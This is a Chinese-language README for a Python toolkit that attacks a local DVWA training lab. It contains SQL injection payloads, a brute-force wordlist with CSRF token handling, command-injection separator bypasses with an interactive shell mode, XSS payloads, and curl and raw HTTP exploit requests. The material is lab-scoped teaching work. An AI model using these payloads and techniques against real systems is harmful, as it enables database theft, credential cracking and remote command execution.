# DVWA SQL 注入验证工具

针对本地 DVWA（Damn Vulnerable Web Application）SQL 注入模块的 Python 验证工具。
默认目标是 `http://127.0.0.1/vulnerabilities/sqli/`，可切换 low / medium / high 三个难度，
自动完成「检测 → 确认 → 提取」三步。

> ⚠️ 仅限本人授权的本地实验环境（DVWA / phpstudy）。请勿用于任何未授权的目标。

## 1. 快速开始

```powershell
cd C:\phpstudy_pro\WWW\sqli_tool

# 1) 创建虚拟环境 .venv 并安装依赖（requests）
powershell -ExecutionPolicy Bypass -File .\bootstrap.ps1

# 2) 一键测试 low / medium / high
.\.venv\Scripts\python.exe sqli.py --level all
```

之后可以直接双击 `run.bat`（内部会带上参数），或：

```powershell
.\run.bat --level high --no-dump
```

想要图形界面（赛博朋克风网页终端）：双击 `run_web.bat`，或

```powershell
.\.venv\Scripts\python.exe webui.py --open
```

浏览器会打开 `http://127.0.0.1:8770/`，详见文末《Web 图形界面》。

### 暴力破解（同一套环境，独立入口）

```powershell
# 用内置常见账号字典跑 low 级别
.\.venv\Scripts\python.exe brute.py

# 或者直接双击 run_brute.bat

# 自定义字典 / 指定级别
.\.venv\Scripts\python.exe brute.py --level high --users admin,gordonb --passwords password,abc123
```

详见文末《暴力破解》。

### 命令执行（同一套环境，独立入口）

```powershell
# 只做检测 + 抓系统指纹
.\.venv\Scripts\python.exe rce.py

# 执行命令（可多次 -x）
.\.venv\Scripts\python.exe rce.py -x "whoami" -x "dir"

# 交互式，像本地 shell 一样
.\.venv\Scripts\python.exe rce.py -i
```

详见文末《命令执行》。

### 反射型 XSS（同一套环境，独立入口）

```powershell
# 跑内置 8 条 payload
.\.venv\Scripts\python.exe xss.py

# 三个级别全测
.\.venv\Scripts\python.exe xss.py -l all

# 用自己的 payload
.\.venv\Scripts\python.exe xss.py -p "<svg onload=alert('haha')>"
```

详见文末《反射型 XSS》。

## 2. 目录结构

```
sqli_tool/
├─ sqli.py                  # 命令行入口（SQL 注入）
├─ brute.py                 # 命令行入口（暴力破解）
├─ rce.py                   # 命令行入口（命令执行）
├─ xss.py                   # 命令行入口（反射型 XSS）
├─ poc_whoami.py            # 独立 PoC：执行 whoami + ipconfig（仅标准库）
├─ poc_xss_alert.py         # 独立 PoC：弹窗 alert('haha')（仅标准库，含探针矩阵）
├─ webui.py                 # Web 控制台入口
├─ bootstrap.ps1            # 建虚拟环境 + 装依赖
├─ run.bat                  # 带 venv 的一键运行（注入）
├─ run_brute.bat            # 带 venv 的一键运行（爆破）
├─ run_rce.bat              # 带 venv 的一键运行（命令执行）
├─ run_xss.bat              # 带 venv 的一键运行（XSS）
├─ run_web.bat              # 一键启动 Web 控制台
├─ requirements.txt         # requests
├─ web/
│  └─ index.html            # 赛博朋克风单页界面（内联 CSS/JS，无外链）
└─ sqlitool/
   ├─ client.py             # HTTP 会话、cookie、按级别提交、页面解析
   ├─ payloads.py           # 各级别的 payload 生成
   ├─ detect.py             # 报错 / UNION / 布尔 / 时间 四重检测
   ├─ extract.py            # 库名、表、列、数据导出
   ├─ brute.py              # 暴力破解引擎（字典、CSRF、命中判定）
   ├─ rce.py                # 命令执行引擎（分隔符探测、指纹、命令下发）
   ├─ xss.py                # 反射型 XSS 引擎（探针、反射分析、PoC URL）
   ├─ console.py            # 彩色输出
   ├─ webapp.py             # Web 后端（标准库 http.server，任务队列 + 增量事件流）
   └─ cli.py                # 命令行与报告
```

## 3. 登录与 cookie

DVWA 需要登录才能访问注入页面。工具默认携带：

```
PHPSESSID=m2rf5dqfh939jj93nts9a96fi0
```

`PHP=xxx` 这类写法会被自动归一成 `PHPSESSID=xxx`。cookie 过期时有两种处理：

```powershell
# 方式一：手动更新 cookie
.\run.bat --cookie "PHPSESSID=新的会话ID"

# 方式二：让工具自己登录（DVWA 默认 admin / password）
.\run.bat --auto-login --user admin --password password
```

安全级别通过 DVWA 的 `security` cookie 控制（本版 DVWA 的 `vulnerabilities/sqli/index.php`
就是按 `$_COOKIE['security']` 选择源码文件的），工具会自动设置，无需手点页面。

## 4. 常用参数

| 参数 | 说明 |
| --- | --- |
| `-l, --level {low,medium,high,all}` | 要测试的难度，默认 `all` |
| `-t, --target URL` | 注入点地址，默认 `http://127.0.0.1/vulnerabilities/sqli/` |
| `-c, --cookie STR` | 登录 cookie |
| `--no-dump` | 只做检测，发现漏洞后立即停止（不进入利用阶段） |
| `--dump-table NAME` | 指定导出表，可重复；默认 `users` |
| `--max-rows N` | 每张表最多导出多少行，默认 10 |
| `--technique {auto,union,boolean,time}` | 指定手法，默认自动（union → boolean → time） |
| `--sleep SEC` | 时间盲注的 SLEEP 秒数，默认 5 |
| `--read-file PATH` | 利用阶段额外尝试 `LOAD_FILE` 读取服务器文件 |
| `--db NAME` | 显式指定目标库名（默认用 `DATABASE()` 自动识别并交叉校验） |
| `--columns N` | 手动指定查询列数（默认自动探测） |
| `--json FILE` | 输出 JSON 报告 |
| `--delay SEC` | 请求间隔，默认 0 |
| `-v` | 打印调试细节（payload、报错原文等） |

## 5. 三个难度的差异（来自实际源码）

| 级别 | 参数 | 上下文 | 特点 |
| --- | --- | --- | --- |
| low | `GET ?id=`（需带 `Submit`） | `user_id = '$id'` 字符串 | 无任何过滤，报错直接回显 |
| medium | `POST id=`（需带 `Submit`） | `user_id = $id` 数字 | 有 `mysqli_real_escape_string`，但数字上下文不需要引号 |
| high | 先 POST `session-input.php` 写 `$_SESSION['id']`，再 GET 页面 | `user_id = '$id' LIMIT 1` | 报错被替换成 `Something went wrong.` |

因此工具对 low/high 使用单引号闭合 + `-- -` 注释，对 medium 使用纯数字拼接的 payload；
high 级别每次注入都是「一个 POST + 一个 GET」两次请求。

## 6. 执行流程：四阶段，检测命中才继续

```
阶段 1/4  注入检测（报错 / UNION / 布尔 / 时间）
             ├─ 未发现 → 流程结束，该级别标记为安全
             └─ 发现   → 打印证据与列数，自动进入下一步
阶段 2/4  数据库指纹与权限（库名精确确认 + 字符集/排序规则/表数量 + 全部库 + 授权对象）
阶段 3/4  表与字段枚举（每张表的字段名、类型、是否可空、键类型）
阶段 4/4  数据导出（默认 users，逐行 CONCAT_WS + LIMIT/OFFSET）
附加      可选 LOAD_FILE 文件读取（--read-file）
```

想只做检测就停下，用 `--no-dump`。

## 7. 检测逻辑

1. **基线**：`id=1` 先确认页面能正常回显数据。
2. **报错探针**：`1'` 制造语法错误，判断数据库报错是否回显（顺带给出列数线索）。
3. **列数探测**：`ORDER BY 1..N`，第一个报错的序号减一即为列数。
4. **UNION 探测**：`UNION SELECT 0x44534831,0x44534832`，用十六进制字面量 `DSH1/DSH2`
   做标记，回显命中即确认注入并锁定列数。
5. **布尔兜底**：UNION 不可用时，比较 `AND 1=1` / `AND 1=2` 的回显差异。
6. **时间兜底**：前两者都不行时，比较 `IF(1=1,SLEEP(5),0)` 与 `IF(1=2,SLEEP(5),0)`
   的响应耗时。若只剩报错线索，则标记为「报错注入（仅确认）」。

确认注入后进入下一步：

* 基础信息：`DATABASE()` / `@@version` / `CURRENT_USER()` / `@@hostname`
* 全部库：`information_schema.schemata`
* 授权对象：`information_schema.user_privileges`
* 表枚举：`information_schema.tables` + `GROUP_CONCAT`
* 列枚举：`information_schema.columns` + `GROUP_CONCAT(... ORDER BY ordinal_position)`
* 数据导出：`CONCAT_WS(0x1f, ...) LIMIT 1 OFFSET n` 逐行取，避开 `group_concat` 长度限制
* 盲注模式：`ASCII(SUBSTR(...)) > mid` 二分逐字符还原（时间盲注则靠 `SLEEP` 判定）

## 8. 典型的输出

```
==============================================================================
  安全级别: low
==============================================================================
[*] 目标: http://127.0.0.1/vulnerabilities/sqli/
[*] 安全级别: low
[+] 会话有效，已进入注入页面
[*] 阶段 1/4 | 注入检测（报错 / UNION / 布尔 / 时间）
[+] 发现 SQL 注入 -> UNION 联合查询注入
    证据: UNION 回显生效（列数 2，注释 '-- -'）: -1' UNION SELECT 0x44534831,0x44534832-- -
    查询列数: 2
[*] 漏洞已确认 -> 自动进入利用阶段
[*] 阶段 2/4 | 数据库指纹与权限
    数据库名: dvwa
    数据库版本: 5.7.26
    当前用户: root@localhost
    数据库主机: localhost
    全部数据库: information_schema, dvwa, mysql, performance_schema, sys
    目标库: dvwa  [来源: DATABASE()] ✓ 库名已直查确认
      字符集: utf8
      排序规则: utf8_general_ci
      表数量: 2
[*] 阶段 3/4 | 表与字段枚举
    数据表: 2 张: guestbook, users
    表 guestbook（3 字段，1 行）
      - comment_id  int(11)  NOT NULL  key=PRI
      - comment     text  NOT NULL
      - name        varchar(100)  NOT NULL
    表 users（8 字段，5 行）
      - user_id      int(11)  NOT NULL  key=PRI
      - first_name   varchar(15)  NOT NULL
      - last_name    varchar(15)  NOT NULL
      - user         varchar(15)  NOT NULL
      - password     varchar(32)  NOT NULL
      - avatar       varchar(100)  NOT NULL
      - last_login   timestamp  NOT NULL
      - failed_login int(11)  NOT NULL
[*] 阶段 4/4 | 数据导出
[*] 导出表 users（列: user_id, first_name, ...，行数: 5）
      user_id | first_name | last_name | user | password | ...
      1 | admin | admin | admin | 5f4dcc3b5aa765d61d8327deb882cf99 | ...
```

## 9. 排错

| 现象 | 处理 |
| --- | --- |
| `会话已失效，目标跳转回 login.php` | 浏览器重新登录 DVWA，复制新的 PHPSESSID；或用 `--auto-login` |
| `请求 ... 失败` / 连接被拒绝 | 确认 phpstudy 的 Apache 与 MySQL 已启动，`http://127.0.0.1/` 能打开 |
| 目标返回空白/`First time using DVWA` | 浏览器访问 `http://127.0.0.1/setup.php` 初始化数据库 |
| 未发现注入 | 用 `-v` 看 payload 与回显；确认 level 与页面下拉框一致 |
| `未枚举到表名` | 会自动回退：库名条件 `hex` → `DATABASE()` → `SCHEMA()`；取数 `GROUP_CONCAT` → 逐行 `ORDER BY 1 LIMIT 1 OFFSET n`。失败时回放最近 6 次探针（payload / 行数 / 报错），把那段贴出来即可定位 |
| 探针显示 `[报错] ... order clause` | UNION 后的 `ORDER BY` 只能用输出列序号（`ORDER BY 1`），不能写表字段名；当前实现已改好 |
| 探针显示 `[空 回显0B]` | 空响应通常是 PHP 致命错误被 `display_errors=Off` 吞掉；已按 `[空响应]` 归类 |
| 取 `information_schema` 的字符串列一律为空 | UNION 的 `Illegal mix of collations`：information_schema 列是 utf8mb3，页面列是连接字符集。工具会先读 `@@collation_connection`，用 `CONVERT(... USING xxx) COLLATE xxx` 对齐，失败后再逐个降级包装重试 |
| `表 ... 导不出数据` | 通常是表为空或字段全为 NULL（`CONCAT_WS` 结果为空串），属正常现象 |
| 中文乱码 | `run.bat` 已 `chcp 65001`；PowerShell 可先执行 `[Console]::OutputEncoding=[Text.Encoding]::UTF8` |
| 浏览器 `ERR_CONNECTION_REFUSED` | Web 服务没在跑。先在终端里启动 `webui.py`，**看到 `地址: http://127.0.0.1:8770/` 这一行**再去访问；窗口一开就消失说明启动崩了，跑 `python webui.py --selftest` 看具体哪一项 `[FAIL]`；端口被占用时会自动顺延到 8771…，以打印出来的地址为准 |

---

## 10. Web 图形界面（赛博朋克风）

命令行版之外，附带一个霓虹终端风格的本地 Web 控制台。**零额外依赖**（只用 Python 标准库
`http.server`），复用同一套 `cli.run_level` 流水线，所以检测/利用结果与命令行完全一致。

### 启动

```powershell
cd C:\phpstudy_pro\WWW\sqli_tool

# 方式一：双击 run_web.bat（会自动开浏览器）

# 方式二：手动起服务
.\.venv\Scripts\python.exe webui.py                 # http://127.0.0.1:8770/
.\.venv\Scripts\python.exe webui.py --port 8780 --open
```

> 界面由 Python 服务提供，不要用 `http://127.0.0.1/sqli_tool/` 访问 —— 那个目录带有
> `.htaccess` 拒绝规则（防止源码被 Apache 直接暴露），属预期行为。

### 参数

| 参数 | 说明 |
| --- | --- |
| `--host` | 监听地址，默认 `127.0.0.1`（**仅本机**，不要改成 `0.0.0.0`） |
| `--port` | 监听端口，默认 `8770`；被占用时自动顺延到 8771…，以启动时打印的地址为准 |
| `--open` | 启动后自动打开默认浏览器 |
| `--selftest` | 只做环境自检（Python 版本 / requests / 界面文件 / 端口 / 暴力破解引擎 / 命令执行引擎 / DVWA 是否在线），不启动服务 |

启动成功的标志是终端里出现这一行：

```
  地址: http://127.0.0.1:8770/
```

**看到这行之前访问必定是 `ERR_CONNECTION_REFUSED`**，因为那时还没有任何进程在监听。
`run_web.bat` 退出前会 `pause`，报错信息不会一闪而过。

### 界面能力

| 区域 | 内容 |
| --- | --- |
| MODE 切换 | 顶部 `SQL INJECTION` / `BRUTE FORCE` / `COMMAND EXEC` / `XSS REFLECT` 四个模式，切换时目标地址自动跟着换（`/sqli/` ↔ `/brute/` ↔ `/exec/` ↔ `/xss_r/`），表单字段随之显隐 |
| CONTROL PANEL | 目标地址、cookie、难度（low / medium / high / all）、技术选择（auto/union/boolean/time）、`max rows`、`detect only`、`auto login`、`verbose`，以及 advanced 里的 `database override` / `read file` / `sleep` / `delay` / 登录账号；爆破模式换成 `max attempts` / `order` / 自定义用户名密码 |
| EXECUTION LOG | 实时终端输出（按 `[*] [+] [!] [-]` 着色），支持 follow / copy / clear，Ctrl+Enter 快速启动 |
| STATS | 状态、命中技术、库名、表数量、请求数、耗时（爆破模式自动改为 wordlist / hits / attempts） |
| LEVEL TABS | low / medium / high 结果切换，红点表示该级别存在注入（或爆破命中） |
| STRUCTURE | 目标库基础信息 + 表 / 字段树（类型、NOT NULL、主键标记）；爆破模式显示扫描摘要 |
| DATA DUMP | 导出的行数据表格，含 `password` 一类字段时用洋红色高亮；爆破模式显示命中的账号密码表 |

### 视觉层（纯 CSS + Canvas，不引用任何图片/字体外链）

| 层 | 实现方式 |
| --- | --- |
| 深空辉光 | 三层 `radial-gradient` 叠加 |
| 地平光晕 | 椭圆径向渐变 + `blur(28px)` |
| 透视网格地板 | `rotateX(72deg)` + 双层网格滚动 + `mask-image` 向远端渐隐 |
| 地平线光带 | 渐变 1px 线 + 双层辉光 + 呼吸动画 |
| 常驻数据雨 | **满屏覆盖、左右不留边**：`width/height: 100%` + JS 锁定元素尺寸（避免 canvas 作为替换元素按内在尺寸伸展，DPR≠1 时尤其明显），单 canvas 双图层持续下落 + 拖尾，约 19fps，洋红列点缀，开场预热 34 帧即铺满。拖尾用 `destination-out` 擦除而非涂黑，画布保持透明，背后的网格地板不会被压暗 |
| 暗角 | **不加**：整层暗角已移除，数据雨与网格一直铺到屏幕四边；页脚小字改用 `text-shadow` 保证可读 |
| 电路走线 | 内联 SVG（四角），`stroke-dashoffset` 让数据沿走线流动 |
| HUD 取景框 | 四角括号 + 上下左右刻度；≥1620px 额外显示竖排标记 |
| CRT 扫掠 | `translateY` 合成层动画（不触发重排） |
| 磷光点阵 | 4px 径向渐变网点 |
| 扫描线 | `repeating-linear-gradient` + `mix-blend-mode: multiply` |

所有背景元素都是 `pointer-events: none`，不影响交互；`prefers-reduced-motion: reduce`
下会停掉地板滚动、地平线呼吸、扫掠与电路流动，数据雨定格为静态图形（只保留预热帧）。
数据雨由 `requestAnimationFrame` 驱动，页面切到后台标签页时自动暂停。

### 接口（前端使用的 JSON API）

| 方法 | 路径 | 说明 |
| --- | --- | --- |
| GET | `/api/health` | 健康检查，返回版本号 |
| POST | `/api/scan` | 提交扫描选项，返回 `{"job_id": "..."}` |
| GET | `/api/job/<id>?cursor=N` | 增量拉取事件（`cursor` 上一次返回的值），含 `status` / `levels` / `error` |
| GET | `/api/jobs` | 最近任务列表 |

任务在后台线程执行，前端每 400ms 用游标增量拉取一次，因此**刷新页面只丢当前视图**，
不影响后端任务本身；同一时间可以连开多个任务（各自独立 HTTP 会话）。

## 11. 暴力破解（brute）

与 SQL 注入模块**同一套环境、同一套 cookie、同一套输出风格**，只是攻击面不同：从
`/vulnerabilities/sqli/` 换成 `/vulnerabilities/brute/`。

```
sqli_tool/brute.py          # 命令行入口
sqli_tool/run_brute.bat     # 双击运行（自动用 .venv）
sqli_tool/sqlitool/brute.py # 引擎：字典、CSRF、命中判定
```

### 11.1 协议来自实际源码（`vulnerabilities/brute/source/*.php`）

| 级别 | 请求方式 | 额外要求 | 失败代价 |
| --- | --- | --- | --- |
| low | `GET ?username=&password=&Login=Login` | 无 | 无延迟 |
| medium | **同样是 GET**（源码读 `$_GET`），输入经 `mysqli_real_escape_string` | 无 | `sleep(2)` |
| high | `GET` + `user_token` | 每请求都要带 CSRF token | `sleep(rand(0,3))` |

判定依据（本版是中文界面，工具同时兼容英文语言包）：

```
成功: <p>欢迎使用密码保护区 {user}</p>
失败: <pre><br />用户名或密码不正确.</pre>
```

> 注意 medium / high 的失败延迟是**服务端**的，改 `--delay` 只能在此基础上更慢，
> 不能更快。所以这两个级别的字典规模要控制，工具开跑前会打印预估耗时。

high 级别的 CSRF 处理流程：先 GET 一次页面取出 `<input type='hidden' name='user_token'
value='...' />`，之后每次提交都带上；响应里 `generateSessionToken()` 会重新签发 token，
工具直接复用（一次请求完成一次尝试）。若 token 失效被 302 打回 `index.php`，会自动重取一次。

### 11.2 用法

```powershell
# 零参数：low 级别 + 内置字典
.\.venv\Scripts\python.exe brute.py

# 只打某个账号的多个密码
.\.venv\Scripts\python.exe brute.py --users admin --passwords password,123456,admin

# 用外部字典（一行一个，# 开头为注释）
.\.venv\Scripts\python.exe brute.py --user-list users.txt --pass-list pass.txt

# 三个难度全跑，结果落盘
.\.venv\Scripts\python.exe brute.py --level all --json brute.json

# 看内置字典长什么样
.\.venv\Scripts\python.exe brute.py --show-wordlist
```

### 11.3 参数

| 参数 | 默认 | 说明 |
| --- | --- | --- |
| `-t, --target` | `http://127.0.0.1/vulnerabilities/brute/` | 目标地址 |
| `-c, --cookie` | `PHPSESSID=m2rf5dqfh939jj93nts9a96fi0` | 与注入工具同一套 cookie，`PHP=` 之类的别名会自动纠正 |
| `-l, --level` | `low` | `low` / `medium` / `high` / `all` |
| `--users` | 内置 12 个 | 逗号或空格分隔 |
| `--passwords` | 内置 15 个 | 逗号或空格分隔 |
| `--user-list` / `--pass-list` | 无 | 从文件读字典，优先级高于 `--users` / `--passwords` |
| `--order` | `password` | `password`=先遍历密码（弱口令命中快）；`user`=先遍历用户 |
| `--max-attempts` | 400 | 组合数上限，防止手滑跑出几万次请求 |
| `--delay` | 0 | 每次请求前额外延迟（秒） |
| `--timeout` | 15 | 单次请求超时，medium 的 2s sleep 要留够余量 |
| `--all` | 关 | 命中后不停止，跑完整份字典（收集全部弱口令） |
| `--shuffle` | 关 | 打乱字典顺序 |
| `--progress-every` | 10 | 每 N 次输出一行进度 |
| `--json` | 无 | 结果写入 JSON |
| `--no-color` / `-v` / `--version` | | 关彩色 / 调试输出 / 版本 |

退出码：`0` 命中，`1` 跑完未命中，`2` 登录态问题，`3` 网络/目标异常。

### 11.4 输出样例（凭据逐字段精确输出）

命中时不会用 `用户名/密码` 这种拼接写法，而是每个字段单独一行、原样输出，
便于直接复制核对：

```
[+] 命中 | 用户名: admin | 密码: password | 第 1 次尝试
[+] 共命中 1 组凭据，用了 1 次尝试
    用户名: admin
    密码  : password
    命中于: 第 1 次尝试
    头像  : http://127.0.0.1/hackable/users/admin.jpg

==============================================================
  汇总
==============================================================
  级别    命中  尝试    请求    耗时
  low     1     1       1       0.21s

==============================================================
  命中凭据（原样输出）
==============================================================
    用户名: admin
    密码  : password
    命中于: 第 1 次尝试
```

一次跑多组（`--all`）或 `--level all` 时，每条凭据前面会带 `凭据 N` 前缀，互不混淆。
Web 界面同样如此：`scan summary` 面板顶部会出现洋红色的 `CRACKED CREDENTIALS` 区块，
`username` / `password` / `attempt` 各自独占一行（点击文本即全选），
`credentials` 表格每行还带一个 `copy` 按钮，一键复制成 `用户名:密码`。

### 11.5 内置字典

```
用户名（12）: admin administrator root user test guest gordonb pablo smithy 1337 dvwa john
密码  （15）: password 123456 password123 admin root 12345678 qwerty letmein abc123
              charley 111111 iloveyou welcome passw0rd dvwa
```

默认按「密码优先」展开，`--max-attempts` 默认 400（12×15=180 组，够用且不会失控）。
DVWA 官方安装脚本灌进去的账号就在这个列表里，所以本地实验环境一般第一次尝试就能命中。

### 11.6 与 SQL 模块的集成点

| 复用项 | 说明 |
| --- | --- |
| cookie 解析 | 同一个 `client.parse_cookie_string()`，`PHP=xxx` / `phpsessid=xxx` 都归一成 `PHPSESSID` |
| 难度控制 | 同一个 `security=<level>` cookie 机制 |
| 输出风格 | 同一个 `Console`（`[*] [+] [!] [-]` 前缀、彩色、`kv`/`section`） |
| Web 控制台 | 顶部模式按钮切到 `BRUTE FORCE`，同一个任务队列、同一份事件流、同一套结果面板（STATS 自动换成 wordlist / hits / attempts，DATA DUMP 换成命中凭据表） |
| 失败提示 | 复用了注入模块的「登录态失效 → 提示重新取 PHPSESSID」的话术 |

### 11.7 排错

| 现象 | 原因 / 处理 |
| --- | --- |
| `会话已失效，目标跳转回 login.php` | PHPSESSID 过期。浏览器重新登录 DVWA，复制新 cookie 用 `-c` 传入 |
| `请求失败: ... Connection refused` | phpstudy 的 Apache 没起，或地址写错 |
| high 级别一直「响应无法识别」 | 极少见：确认目标确实是 high（cookie `security=high`），或先用 `-v` 看请求细节 |
| medium 跑得很慢 | 正常：每次失败服务端 `sleep(2)`，100 次就是 200 秒 |
| 一直未命中 | 先 `--show-wordlist` 确认字典，再对 DVWA 复核账号（`users` 表里的 `user` / `password` 字段） |

## 12. 命令执行（rce）

第三个工具，依然共用同一套环境、cookie 和输出风格，攻击面换成 `/vulnerabilities/exec/`。

```
sqli_tool/rce.py            # 命令行入口
sqli_tool/run_rce.bat       # 双击运行（自动用 .venv）
sqli_tool/sqlitool/rce.py   # 引擎：分隔符探测、指纹、命令下发
```

### 12.1 协议来自实际源码（`vulnerabilities/exec/source/*.php`）

服务端把 `ip` 直接拼进 `shell_exec('ping  ' . $ip)`，Windows 下由 `cmd.exe` 解释：

| 级别 | 方法 | 黑名单（`str_replace` 删除） | 绕过方式 |
| --- | --- | --- | --- |
| low | POST | 无 | `&` / `\|` / `&&` / `;` 全可用 |
| medium | POST | `&&`、`;` | `&` 或 `\|` |
| high | POST | `&` `;` **`\| `（竖线+空格）** `-` `$` `(` `)` 反引号 `\|\|` | **`\|` 后面不加空格**：`127.0.0.1\|whoami` |
| impossible | POST | 四段纯数字白名单 + CSRF | 不可注入 |

工具按 `&` → `|` → `|(无空格)` → `&&` → `;` 的顺序**自动探测**，用 `echo <随机标记>` 确认命令真的执行了。

> ⚠️ high 级别会把 `-` 一并删掉，所以含减号的参数（`ping -n 1`、`dir /-c`）会被打坏，
> 工具会在输出里提醒。另外 `(` `)` 被删，`$(...)`、`for /f` 之类也用不了。

### 12.2 用法

```powershell
# 只检测 + 抓指纹（系统/用户/主机/当前目录）
.\.venv\Scripts\python.exe rce.py

# 执行命令，-x 可重复
.\.venv\Scripts\python.exe rce.py -x "whoami" -x "ipconfig"

# 用预设
.\.venv\Scripts\python.exe rce.py --preset ip --preset users

# 交互式（像本地 shell，输入 exit 退出）
.\.venv\Scripts\python.exe rce.py -i

# 三个难度全测
.\.venv\Scripts\python.exe rce.py --level all -x "whoami" --json rce.json
```

### 12.3 参数

| 参数 | 默认 | 说明 |
| --- | --- | --- |
| `-t, --target` | `http://127.0.0.1/vulnerabilities/exec/` | 目标地址 |
| `-c, --cookie` | `PHPSESSID=m2rf5dqfh939jj93nts9a96fi0` | 与另两个工具同一套 cookie |
| `-l, --level` | `low` | `low` / `medium` / `high` / `all` |
| `-x, --cmd` | 无 | 要执行的命令，可重复；数据里含换行时按行拆开 |
| `--preset` | 无 | `whoami` `hostname` `ip` `dir` `users` `task` `ver` `env`，可重复 |
| `--list-presets` | | 列出全部预设后退出 |
| `-i, --interactive` | 关 | 交互式执行，单级别 |
| `--delay` / `--timeout` | 0 / 25 | 请求间隔与超时 |
| `--json` | 无 | 结果写入 JSON |
| `--no-color` / `-v` | | 关彩色 / 调试输出 |

退出码：`0` 可注入，`1` 不可注入，`2` 登录态问题，`3` 网络/目标异常。

### 12.4 为什么用一对标记包住命令

`ping` 自己会输出 4 行，直接取 `<pre>` 全是噪声。所以每条命令的实际 payload 是：

```
127.0.0.1 & echo DSHB1A2B3C & whoami & echo DSHE1A2B3C
               ↑ 开始标记                    ↑ 结束标记
```

取两个标记之间的内容就是**干净的命令输出**，与 ping 的回显彻底分开。

### 12.5 输出样例

```
[+] 命令分隔符可用: '&' -> 127.0.0.1 & echo DSH8F3A21C4

==============================================================
  指纹
==============================================================
    系统: Windows
    版本: Microsoft Windows [Version 10.0.19045.xxxx]
    用户: nt authority\system
    主机: DESKTOP-XXXXXX
    目录: C:\phpstudy_pro\WWW\vulnerabilities\exec
[!] 当前账号具有高权限（system / administrator / root）

==============================================================
  命令执行
==============================================================
$ whoami
  nt authority\system
```

### 12.6 与另外两个工具的集成点

| 复用项 | 说明 |
| --- | --- |
| cookie 解析 | 同一个 `client.parse_cookie_string()` |
| 难度控制 | 同一个 `security=<level>` cookie |
| 会话失效处理 | 302 跳 `login.php` 时统一报「会话已失效」，提示换 PHPSESSID |
| 输出风格 | 同一个 `Console` |
| Web 控制台 | 顶部切到 `COMMAND EXEC`，多处输入框一次下发多条命令；STATS 换成 separator / user / requests，右侧面板变成 `command output`（等宽字体、逐条带 `$ 命令` 标题） |

### 12.7 排错

| 现象 | 原因 / 处理 |
| --- | --- |
| `未找到可用的命令分隔符` | 目标不可注入，或级别与预期不符（确认 cookie `security`） |
| `输入被白名单校验拦截（页面提示「无效的 IP」）` | 该级别是 impossible，属正常结果 |
| high 下命令「少了一半」 | `-` 被过滤删掉了，换用不含减号的写法 |
| `目标返回跳转（HTTP 302）` | 多半是 impossible 的 CSRF 校验在拦截，或会话已过期 |
| 输出是乱码 | 中文 Windows 的 `ping`/`dir` 输出是 GBK，工具会自动按 UTF-8 → GBK → latin-1 逐级解码 |

## 13. whoami PoC 与防火墙分析

### 13.1 独立 PoC（whoami + ipconfig）

`poc_whoami.py` 只用 Python 标准库（不需要 requests、不需要 `.venv`），可以单独拷到任何机器上跑。
**默认执行两条命令**：`whoami`（当前账号）和 `ipconfig`（网络配置）。

```powershell
cd C:\phpstudy_pro\WWW\sqli_tool
.\.venv\Scripts\python.exe poc_whoami.py                  # 系统 python 也行
.\.venv\Scripts\python.exe poc_whoami.py --dry-run        # 只打印 payload，不发请求
.\.venv\Scripts\python.exe poc_whoami.py -l high
.\.venv\Scripts\python.exe poc_whoami.py -x "whoami /all" -x "ipconfig /all" -x "systeminfo"
```

它做的事情：

1. 先发一个**无害的** `ip=127.0.0.1` 作基线（确认链路是通的）
2. 依次用 `&` `|` `|(无空格)` `&&` `;` 拼接**第一条命令**做探测
3. 探测成功后，**剩下的命令复用同一个分隔符**继续执行
4. 全部失败时自动进入**判别模式**，给出网络层 / 会话层 / WAF / 应用层过滤的结论

`-x` 可以重复，追加多少条就执行多少条；不写 `-x` 就用默认的 `whoami` + `ipconfig`。

成功输出：

```
[+] PoC 成功，分隔符 ' & '，共执行 2 条命令
====================================================================
  payload : 127.0.0.1 & echo DSHPOCBEGIN & <命令> & echo DSHPOCEND

  $ whoami    （0.061s）
      nt authority\system

  $ ipconfig    （0.078s）
      Windows IP 配置

      以太网适配器 以太网:
         连接特定的 DNS 后缀 . . . . . . . :
         IPv4 地址 . . . . . . . . . . . . : 192.168.1.10
         子网掩码  . . . . . . . . . . . . : 255.255.255.0
         默认网关. . . . . . . . . . . . . : 192.168.1.1
====================================================================
```

> `ipconfig` 不含减号，所以三个级别都能执行；但 `ipconfig /all` 里的 `/all` 是斜杠参数，
> 不受 high 级别删减号的影响。

等价的 curl（注意必须用 `--data-urlencode`，否则 `&` 会被当成参数分隔符）：

```bat
curl -i -s -X POST "http://127.0.0.1/vulnerabilities/exec/" ^
  -H "Cookie: PHPSESSID=m2rf5dqfh939jj93nts9a96fi0; security=low" ^
  --data-urlencode "ip=127.0.0.1 & whoami" ^
  --data "Submit=Submit"
```

原始 HTTP：

```
POST /vulnerabilities/exec/ HTTP/1.1
Host: 127.0.0.1
Cookie: PHPSESSID=m2rf5dqfh939jj93nts9a96fi0; security=low
Content-Type: application/x-www-form-urlencoded
Content-Length: 37
Connection: close

ip=127.0.0.1+%26+whoami&Submit=Submit
```

### 13.2 防火墙分析

「防火墙」其实是三类完全不同的东西，判别方式也不同：

| 判别点 | 网络层防火墙 | WAF（应用防火墙） | 应用层过滤（DVWA 黑名单） |
| --- | --- | --- | --- |
| TCP 连接 | 拒绝 / 超时 | 正常建立 | 正常建立 |
| HTTP 状态码 | 无响应 | 400 / 403 / 406 / 418 / 451 / 501 / 503 | 200 |
| 响应体 | 无 | **拦截页**（长度/标题都和 DVWA 不同） | DVWA 正常页面 |
| `<pre>` 回显 | 无 | 无 | 有 ping 回显，但命令没执行 |
| Server / X-Powered-By | — | 可能变成 nginx / cloudflare / 安全狗 | Apache + PHP 不变 |
| 换分隔符试试 | 全都没用 | 部分能过 | 逐级递减（low 全过，high 只剩 `\|`） |

PoC 的判别逻辑就是拿**基线请求**和**注入请求**做对照：

```
基线   ip=127.0.0.1                        -> 200, 正常 ping 回显
对照   ip=127.0.0.1'"%00<>&|`;(){}[]      -> 看状态码/长度/耗时/标题/特征头
```

- 状态码变成 403/406/418 → **WAF 拦截**，请求根本没进 PHP
- 状态码仍 200 但响应体长度差异 > 25% → 可能有前置代理返回了挑战页
- 状态码 200、`<pre>` 里有 ping 回显、命令没执行 → **应用层黑名单**，不是防火墙
- 页面提示「无效的 IP」→ impossible 级别的白名单，也不是防火墙
- 连接超时 / 连接重置 → 网络层 DROP（超时）或 REJECT（重置）

**注意本机的实际情况**：`127.0.0.1` 走回环，不经过物理网卡，Windows 防火墙默认不拦回环；phpstudy 的 Apache 也没装 ModSecurity。所以本地 PoC 失败时，**先怀疑这三件事，而不是防火墙**：

1. Apache 没启动（`netstat -ano | findstr :80`）
